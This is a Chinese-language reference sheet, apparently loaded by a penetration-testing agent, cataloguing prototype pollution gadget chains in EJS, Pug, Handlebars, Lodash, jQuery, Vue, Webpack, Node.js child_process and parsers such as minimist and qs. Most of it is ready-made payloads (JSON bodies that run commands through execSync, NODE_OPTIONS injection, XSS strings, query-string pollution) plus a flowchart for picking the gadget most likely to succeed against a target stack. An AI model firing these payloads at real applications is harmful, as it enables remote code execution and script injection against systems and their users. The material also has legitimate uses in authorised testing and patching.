# 原型污染 — 已知利用链参考

> **加载判据**：原型污染利用的完整 gadget 表。
## 1. EXPRESS 模板引擎（服务端 → RCE）

### EJS（Embedded JavaScript）

| 被污染属性 | 载荷 | 触发点 | 影响 | 受影响版本 |
|---|---|---|---|---|
| `outputFunctionName` | `"x;process.mainModule.require('child_process').execSync('id');s"` | 任意 `res.render()` 调用 | RCE | 所有会合并 `opts` 的版本 |
| `destructuredLocals` | 通过数组注入控制变量声明 | `res.render()` | RCE | EJS 3.x |
| `escapeFunction` | 用代码替换转义函数 | 带 HTML 转义的 `res.render()` | RCE | EJS 2.x–3.x |
| `client` | `true` → 改变编译模式 | `res.render()` | 改变代码路径 | 所有版本 |

```json
{"__proto__":{"outputFunctionName":"x;process.mainModule.require('child_process').execSync('COMMAND');s"}}
```

### Pug（原 Jade）

| 被污染属性 | 载荷 | 触发点 | 影响 | 受影响版本 |
|---|---|---|---|---|
| `block` | `{"type":"Text","val":"x]);process.mainModule.require('child_process').execSync('COMMAND');//"}` | `pug.compile()` / `pug.render()` | RCE | Pug 2.x–3.x |
| `self` | `true` + `line` 注入 | 模板编译 | RCE | Pug 2.x |
| `debug` | `true` → 输出源码 | 模板编译 | 信息泄漏 | 所有版本 |
| `compileDebug` | `true` → 携带调试信息 | 模板编译 | 信息泄漏 | 所有版本 |

```json
{"__proto__":{"block":{"type":"Text","val":"x]);process.mainModule.require('child_process').execSync('COMMAND');//"}}}
```

### Jade（遗留版本）

| 被污染属性 | 载荷 | 触发点 | 影响 | 受影响版本 |
|---|---|---|---|---|
| `self` | `true` | `jade.render()` | 改变代码路径 → RCE 链 | Jade 1.x |
| `debug` | `true` | 编译 | 源码泄漏 | 所有版本 |

### Mustache / Handlebars

| 被污染属性 | 载荷 | 触发点 | 影响 | 受影响版本 |
|---|---|---|---|---|
| `type` | 带恶意 body 的 `"Program"` | `Handlebars.compile()` | RCE | Handlebars 4.x |
| `allowProtoMethodsByDefault` | `true` | 任意模板渲染 | 开放原型方法访问 | Handlebars 4.6+ |
| `allowProtoPropertiesByDefault` | `true` | 任意模板渲染 | 开放原型属性访问 | Handlebars 4.6+ |
| `helpers` | 自定义 helper 函数 | 含 `{{helper}}` 的模板 | RCE | 所有版本 |

```json
{"__proto__":{"allowProtoMethodsByDefault":true,"allowProtoPropertiesByDefault":true}}
```

### Nunjucks

| 被污染属性 | 载荷 | 触发点 | 影响 | 受影响版本 |
|---|---|---|---|---|
| `type` | 值为含恶意代码的 `"Code"` | `nunjucks.render()` | RCE | Nunjucks 3.x |
| `autoesc` | `false` → 关闭自动转义 | 模板渲染 | XSS 危害升级 | 所有版本 |

### Twig.js

| 被污染属性 | 载荷 | 触发点 | 影响 | 受影响版本 |
|---|---|---|---|---|
| `allowInlineIncludes` | `true` | 模板 include | 文件包含 | Twig.js 1.x |
| `rethrow` | 自定义函数 | 错误处理 | 代码执行 | Twig.js 1.x |
## 2. LODASH

| 被污染属性 | 载荷 | 触发点 | 影响 | 受影响版本 |
|---|---|---|---|---|
| `sourceURL` | `"\u000ajavascript:alert(1)//"` | 执行 `_.template()` | XSS | Lodash < 4.17.21 |
| `template` | 模板字符串 | `_.template()` | 代码注入 | 所有版本 |
| `imports._.templateSettings.interpolate` | 自定义正则 | `_.template()` | 代码注入 | 所有版本 |

易受攻击的函数（合并汇聚点，非 gadget）：
- `_.merge(target, source)` — 深度合并，会写入原型
- `_.defaultsDeep(target, source)` — 同上
- `_.set(obj, path, value)` — 若 path 为 `__proto__.x`
- `_.setWith(obj, path, value)` — 同上

```javascript
// 通过 merge 造成污染：
_.merge({}, JSON.parse('{"__proto__":{"sourceURL":"\\u000ajavascript:alert(1)//"}}'));
// 触发：
_.template('hello')();
```## 3. JQUERY

| 被污染属性 | 载荷 | 触发点 | 影响 | 受影响版本 |
|---|---|---|---|---|
| `innerHTML` | `"<img src=x onerror=alert(1)>"` | DOM 操作 | XSS | jQuery 2.x–3.x |
| `src` | `"javascript:alert(1)"` | 创建元素 | XSS | 所有版本 |
| `href` | `"javascript:alert(1)"` | 创建链接 | XSS | 所有版本 |
| `text` | 恶意字符串 | 对空元素调用 `.text()` | 内容注入 | 所有版本 |

易受攻击的函数（合并汇聚点）：
- `$.extend(true, {}, userInput)` — 首参为 `true` 的深度合并
- `$.fn.extend()` — 若以攻击者输入调用
## 4. ANGULAR.JS（1.x）

| 被污染属性 | 载荷 | 触发点 | 影响 | 受影响版本 |
|---|---|---|---|---|
| `__defineGetter__` | 覆盖 toString/valueOf | `$interpolate` / `$compile` | XSS | Angular 1.x |
| `$parent` | 操纵作用域链 | 模板表达式 | 沙箱绕过 | Angular 1.x < 1.6 |
| `charset` | 修改字符集 | HTTP 拦截器 | 响应篡改 | Angular 1.x |

Angular 沙箱逃逸 + PP：若 PP 能关闭沙箱检查，`{{constructor.constructor('alert(1)')()}}` 可能生效。
## 5. VUE.JS

| 被污染属性 | 载荷 | 触发点 | 影响 | 受影响版本 |
|---|---|---|---|---|
| `template` | `"<div v-html='\"<img src=x onerror=alert(1)>\"'></div>"` | 未显式指定模板时创建组件 | XSS | Vue 2.x |
| `render` | 自定义 render 函数 | 组件挂载 | 代码执行 | Vue 2.x |
| `staticRenderFns` | render 函数数组 | 组件渲染 | 代码执行 | Vue 2.x |
| `compilerOptions` | 修改编译选项 | 模板编译 | 多种影响 | Vue 3.x |
## 6. WEBPACK

| 被污染属性 | 载荷 | 触发点 | 影响 | 受影响版本 |
|---|---|---|---|---|
| `output.library` | 修改库名 | 构建过程 | 输出产物中注入代码 | Webpack 4.x–5.x |
| `output.auxiliaryComment` | 通过注释注入代码 | 构建过程 | 构建产物中 XSS | Webpack 4.x |
| `devtool` | `"eval"` → 启用 eval 模式 | 构建过程 | 打开代码执行路径 | Webpack 4.x–5.x |

Webpack 的 PP 在**构建期**而非运行期可利用。在 CI/CD 攻击链中很有价值。
## 7. FASTIFY

| 被污染属性 | 载荷 | 触发点 | 影响 | 受影响版本 |
|---|---|---|---|---|
| `reply.view` 选项 | 模板引擎选项（同 EJS/Pug gadget） | `reply.view()` | RCE | Fastify + point-of-view |
| `rewriteUrl` | URL 重写函数 | 请求路由 | 访问控制绕过 | Fastify 3.x |
| `schema` | 修改校验 schema | 路由校验 | 校验绕过 | Fastify 3.x–4.x |
## 8. NODE.JS 核心

| 被污染属性 | 载荷 | 触发点 | 影响 | 受影响版本 |
|---|---|---|---|---|
| `shell` | `"node"` 或 `"/bin/sh"` | 未显式指定 shell 的 `child_process.spawn()` | RCE | 所有 Node.js |
| `NODE_OPTIONS` | `"--require /path/to/evil.js"` | `child_process.fork()` / `.spawn()` | RCE | Node.js 8+ |
| `argv0` | 恶意参数 | `child_process.spawn()` | 代码注入 | 所有版本 |
| `env` | 自定义环境变量 | 未显式指定 env 的 `child_process.spawn()` | 环境变量注入 | 所有版本 |
| `input` | stdin 数据 | `child_process.execSync()` | 数据注入 | 所有版本 |
| `stdio` | 修改 stdio 配置 | `child_process.spawn()` | 操纵文件描述符 | 所有版本 |

```json
{"__proto__":{"shell":"node","NODE_OPTIONS":"--require /proc/self/cmdline"}}
```## 9. 其他库

### minimist（参数解析器）

```bash
# 命令行参数污染：
node app.js --__proto__.polluted yes
# 污染 Object.prototype.polluted = "yes"
```

受影响：minimist < 1.2.6

### yargs

与 minimist 类似 —— 命令行参数解析可能污染原型。

### qs（查询字符串解析器）

```
# URL 查询污染：
?__proto__[polluted]=yes
?__proto__.polluted=yes
```

qs 版本 < 6.0.4 允许通过嵌套方括号进行原型污染。

### destr（JSON 解析器）

```javascript
destr('{"__proto__":{"polluted":"yes"}}')
// 旧版本在 JSON 解析时允许 PP
```

### json5

```javascript
JSON5.parse('{"__proto__":{"polluted":"yes"}}')
// 旧版本可能污染原型
```## 10. GADGET 选择流程图

```
已确认目标技术栈？
│
├── 服务端 Node.js
│   ├── Express + 模板引擎？
│   │   ├── EJS → outputFunctionName（成功率最高）
│   │   ├── Pug → block.type + block.val
│   │   ├── Handlebars → allowProtoMethodsByDefault + template 链
│   │   ├── Nunjucks → type: Code
│   │   └── 未知 → 先试 EJS gadget（最常见）
│   │
│   ├── Fastify + point-of-view？
│   │   └── 同样的模板 gadget 可通过 reply.view 生效
│   │
│   ├── 使用了 child_process？（任何 Node.js 应用基本都有）
│   │   └── shell + NODE_OPTIONS → 通用 Node.js RCE
│   │
│   └── 无模板 / 无 child_process？
│       └── 尝试污染 status/header 以演示影响
│
├── 客户端 JavaScript
│   ├── jQuery？
│   │   └── $.extend(true,...) 汇聚点 + innerHTML/src gadget
│   │
│   ├── Lodash？
│   │   └── _.merge/defaultsDeep 汇聚点 + _.template sourceURL gadget
│   │
│   ├── Angular 1.x？
│   │   └── $interpolate + 沙箱绕过
│   │
│   ├── Vue 2.x？
│   │   └── 污染 template 属性
│   │
│   └── 以上都不是？
│       └── 通用 DOM 属性污染（src、href、innerHTML）
│
└── 构建流水线（CI/CD）
    └── Webpack output.library / devtool 污染
```
